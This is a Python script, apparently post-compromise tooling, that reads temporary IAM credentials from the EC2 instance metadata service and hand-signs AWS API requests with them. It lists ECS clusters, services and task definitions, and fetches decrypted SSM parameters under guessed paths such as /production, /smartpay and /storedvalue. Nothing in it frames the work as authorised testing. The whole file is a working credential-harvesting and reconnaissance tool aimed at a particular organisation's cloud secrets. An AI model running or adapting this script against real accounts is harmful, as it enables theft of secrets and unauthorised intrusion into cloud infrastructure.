import os, json, hashlib, hmac, datetime, urllib.request, urllib.parse, urllib.error, socket

META = 'http://169.254.169.254'

def meta(path, token=None):
    req = urllib.request.Request(META + path)
    if token: req.add_header('X-aws-ec2-metadata-token', token)
    return urllib.request.urlopen(req, timeout=5).read().decode()

def getcreds():
    tok = urllib.request.urlopen(urllib.request.Request(META + '/latest/api/token', method='PUT', headers={'X-aws-ec2-metadata-token-ttl-seconds': '120'}), timeout=5).read().decode()
    role = meta('/latest/meta-data/iam/security-credentials/', tok).strip()
    j = json.loads(meta('/latest/meta-data/iam/security-credentials/' + role, tok))
    return j['AccessKeyId'], j['SecretAccessKey'], j['Token'], j.get('Expiration')

AK, SK, TOK, EXP = getcreds()

def _h(k, m): return hmac.new(k, m.encode(), hashlib.sha256).digest()

def call(service, region, method, url, body=b'', extra=None, timeout=20):
    if isinstance(body, str): body = body.encode()
    p = urllib.parse.urlsplit(url); host = p.netloc
    query = urllib.parse.urlencode(sorted(urllib.parse.parse_qsl(p.query, keep_blank_values=True)))
    uri = urllib.parse.quote(p.path or '/', safe='/-_.~')
    now = datetime.datetime.utcnow()
    amzdate = now.strftime('%Y%m%dT%H%M%SZ'); date = now.strftime('%Y%m%d')
    ph = hashlib.sha256(body).hexdigest()
    hdrs = {'host': host, 'x-amz-date': amzdate, 'x-amz-security-token': TOK}
    if body and service != 's3':
        hdrs['content-type'] = 'application/x-www-form-urlencoded; charset=utf-8'
    if extra:
        for k, v in extra.items(): hdrs[k.lower()] = v
    signed = ';'.join(sorted(hdrs))
    ch = ''.join('%s:%s\n' % (k, hdrs[k].strip()) for k in sorted(hdrs))
    canon = '\n'.join([method, uri, query, ch, signed, ph])
    scope = '%s/%s/%s/aws4_request' % (date, region, service)
    sts = '\n'.join(['AWS4-HMAC-SHA256', amzdate, scope, hashlib.sha256(canon.encode()).hexdigest()])
    k = _h(('AWS4' + SK).encode(), date); k = _h(k, region); k = _h(k, service); k = _h(k, 'aws4_request')
    sig = hmac.new(k, sts.encode(), hashlib.sha256).hexdigest()
    auth = 'AWS4-HMAC-SHA256 Credential=%s/%s, SignedHeaders=%s, Signature=%s' % (AK, scope, signed, sig)
    full = url.split('?')[0] + ('?' + query if query else '')
    req = urllib.request.Request(full, data=(body if method != 'GET' else None), method=method)
    for kk, vv in hdrs.items():
        if kk == 'host': continue
        req.add_header(kk, vv)
    req.add_header('Authorization', auth)
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return 0, str(e).encode()

def jcall(svc, target, body='{}', region='eu-west-1'):
    return call(svc, region, 'POST', 'https://%s.%s.amazonaws.com/' % (svc, region), body,
                {'content-type': 'application/x-amz-json-1.1', 'x-amz-target': target})

def qcall(svc, action, ver, extra='', region='eu-west-1'):
    body = 'Action=%s&Version=%s%s' % (action, ver, extra)
    return call(svc, region, 'POST', 'https://%s.%s.amazonaws.com/' % (svc, region), body)

out = []
def o(s):
    out.append(s)
    print(s, flush=True)

o('AK %s exp %s' % (AK[:14], EXP))

st, b = qcall('sts', 'GetCallerIdentity', '2011-06-15')
o('STS %s %s' % (st, b.decode('utf8', 'replace')[:260]))

# ECS clusters
st, b = jcall('ecs', 'AmazonEC2ContainerServiceV20141113.ListClusters', '{}')
try: clusters = json.loads(b).get('clusterArns', [])
except Exception: clusters = []
o('ECS clusters(%d) %s | %s' % (len(clusters), clusters[:3], b[:200].decode('utf8','replace') if st!=200 else ''))

for c in clusters[:6]:
    st, b = jcall('ecs', 'AmazonEC2ContainerServiceV20141113.ListServices', json.dumps({'cluster': c}))
    try: svcs = json.loads(b).get('serviceArns', [])
    except Exception: svcs = []
    o('SVC %s -> %s %s' % (c.split('/')[-1], len(svcs), [x.split('/')[-1] for x in svcs][:12]))

st, b = jcall('ecs', 'AmazonEC2ContainerServiceV20141113.ListTaskDefinitions', '{}')
try:
    tds = json.loads(b).get('taskDefinitionArns', [])
    o('TASKDEFS %d %s .. %s' % (len(tds), tds[:2], tds[-2:]))
except Exception:
    o('TASKDEFS st=%s %s' % (st, b[:200].decode('utf8','replace')))

# SSM parameters
st, b = jcall('ssm', 'AmazonSSM.DescribeParameters', '{}')
try:
    d = json.loads(b); ps = d.get('Parameters', [])
    o('SSM params %d: %s' % (len(ps), [p.get('Name') for p in ps][:15]))
except Exception:
    o('SSM st=%s %s' % (st, b[:200].decode('utf8','replace')))

for path in ['/', '/wellbeing', '/production', '/prod', '/rg', '/smartpay', '/svs', '/storedvalue']:
    st, b = jcall('ssm', 'AmazonSSM.GetParametersByPath', json.dumps({'Path': path, 'Recursive': True, 'WithDecryption': True, 'MaxResults': 50}))
    if st == 200:
        try:
            d = json.loads(b); ps = d.get('Parameters', [])
            o('SSMPATH %s -> %d %s' % (path, len(ps), [p['Name'] for p in ps][:10]))
        except Exception: pass
    else:
        o('SSMPATH %s st=%s %s' % (path, st, b[:120].decode('utf8','replace')))

o('END')
